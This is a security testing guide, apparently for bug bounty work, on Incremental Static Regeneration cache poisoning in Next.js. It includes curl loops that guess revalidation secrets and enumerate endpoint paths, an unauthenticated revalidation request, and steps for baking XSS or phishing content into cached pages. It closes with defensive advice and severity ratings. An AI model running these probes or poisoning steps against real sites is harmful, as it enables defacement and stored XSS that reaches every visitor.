# Next.js Incremental Static Regeneration (ISR) Cache Poisoning

## Overview

ISR serves statically generated pages that revalidate in background at configurable intervals. During revalidation window, old page is served while new version is generated — timing window where attacker-influenced data can be cached and served to all subsequent users. On-demand revalidation endpoints (commonly `/api/revalidate`) that accept secret token can be exploited if secret is leaked, guessed, or missing, allowing attacker to trigger revalidation with poisoned data at will.

## ISR Architecture and Attack Surface

ISR pages are configured with `revalidate` interval:

```javascript
// Pages Router
export async function getStaticProps() {
    const data = await fetchExternalData();
    return {
        props: { data },
        revalidate: 60  // Regenerate at most every 60 seconds
    };
}

// App Router
export const revalidate = 60;
```

`stale-while-revalidate` pattern:
1. First request after revalidation interval triggers background regeneration
2. Stale page is served immediately to requesting user
3. Next request receives newly generated page
4. All subsequent requests receive cached version until next revalidation

**Cache headers indicating ISR:**
```
x-nextjs-cache: HIT        # Serving cached version
x-nextjs-cache: MISS       # First request, generating page
x-nextjs-cache: STALE      # Serving stale version, regenerating in background
Cache-Control: s-maxage=60, stale-while-revalidate
```

## On-Demand Revalidation Endpoint Exposure

Next.js documents on-demand revalidation via API routes:

```javascript
// pages/api/revalidate.js (common implementation)
export default async function handler(req, res) {
    if (req.query.secret !== process.env.REVALIDATION_SECRET) {
        return res.status(401).json({ message: 'Invalid token' });
    }
    await res.revalidate('/path-to-revalidate');
    return res.json({ revalidated: true });
}
```

**Attack vectors for revalidation endpoint:**

### Missing secret check

Some implementations omit secret validation entirely:

```javascript
// Vulnerable: no authentication
export default async function handler(req, res) {
    const path = req.query.path;
    await res.revalidate(path);
    return res.json({ revalidated: true });
}
```

Test by calling endpoint directly:

```http
GET /api/revalidate?path=/target-page HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
{"revalidated": true}
```

### Leaked or guessable secret

Common secret values found in source code, environment file leaks, or Git history:

```bash
# Test common secrets
for secret in "revalidation-secret" "secret" "my-secret" \
  "revalidate-secret" "REVALIDATION_SECRET" "next-revalidate" \
  "" "null" "undefined"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://target.example.com/api/revalidate?secret=$secret&path=/")
    echo "$secret: $status"
done
```

Secrets may also leak via:
- `.env` files exposed at `/.env` or through path traversal
- Client-side JavaScript bundles (if `NEXT_PUBLIC_` prefix is accidentally used)
- Git repository history
- Error messages that reflect expected secret

### Endpoint path enumeration

Revalidation endpoint may not be at documented `/api/revalidate`:

```bash
# Common revalidation endpoint paths
for path in "/api/revalidate" "/api/revalidate-path" "/api/revalidate-page" \
  "/api/isr-revalidate" "/api/cache/revalidate" "/api/purge" \
  "/api/invalidate" "/api/refresh"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://target.example.com$path")
    echo "$path: $status"
done
```

## Cache Poisoning During Revalidation Window

If ISR page fetches data from external source that attacker can influence, poisoning occurs when background regeneration reads attacker's data:

### Scenario: User-generated content in ISR pages

1. ISR page displays list of recent reviews, cached for 60 seconds
2. Attacker submits review containing malicious content (XSS payload, phishing link, misinformation)
3. Attacker waits for revalidation window (or triggers on-demand revalidation if endpoint is accessible)
4. ISR page regenerates, including attacker's malicious content
5. All users receive cached poisoned page for next revalidation cycle

### Scenario: API data manipulation

1. ISR page fetches product data from internal API
2. Attacker compromises or manipulates API response (via SSRF, API key theft, or direct API access)
3. During revalidation, poisoned API response is baked into static page
4. Poisoned content is served from CDN cache to all users

## Cache Key Manipulation

ISR cache keys are based on URL path and (in some configurations) query parameters. Manipulating cache key can cause different versions of page to be cached:

```http
# Normal page — cached version
GET /products/widget HTTP/1.1
x-nextjs-cache: HIT

# Query parameter variation — may create a separate cache entry
GET /products/widget?utm_source=attacker HTTP/1.1
x-nextjs-cache: MISS

# If the page's data source is influenced by query parameters,
# the attacker can poison the cache for this specific cache key
```

**Path variation cache splitting:**

```http
# These may be treated as different cache keys:
/products/widget
/products/widget/
/products/Widget
/products/widget?
```

## Detection Methodology

1. **Check for ISR**: look for `x-nextjs-cache` headers and `Cache-Control: s-maxage` headers
2. **Enumerate revalidation endpoints**: test common paths with and without secret parameters
3. **Test revalidation timing**: make requests to ISR page, note when `x-nextjs-cache` transitions from `HIT` to `STALE` to `HIT` (with updated content)
4. **Test data source influence**: determine if attacker-controllable data (user content, API parameters) is included in ISR-rendered page
5. **Test on-demand revalidation**: if endpoint is accessible, trigger revalidation and verify page updates

## Validation and Impact

**CONFIRM:** Trigger revalidation (via on-demand endpoint or by waiting for revalidation interval) after modifying data source. Verify cached page now contains modified data by checking response when `x-nextjs-cache: HIT`.

**EXPLOIT:** Inject malicious content (XSS payload, phishing content, modified pricing, misinformation) that is served to all users from CDN cache until next revalidation cycle.

**Severity:** **P2** when cache poisoning enables stored XSS affecting all users. **P3** when it enables content manipulation without script execution. **P4** when revalidation endpoint is accessible but no impactful content modification is achievable.

## Key Takeaways

- On-demand revalidation endpoints must be authenticated. Secret should be strong random value, never hardcoded or committed to version control.
- ISR pages that include user-generated content are inherently susceptible to cache poisoning — content is baked into static HTML served to all users.
- `stale-while-revalidate` pattern means poisoned content is served for at least one full revalidation interval. For pages with long revalidation times (hours/days), impact window is significant.
- Defense: validate and sanitize all data included in ISR pages, use short revalidation intervals for user-influenced content, and protect revalidation endpoints with strong authentication.
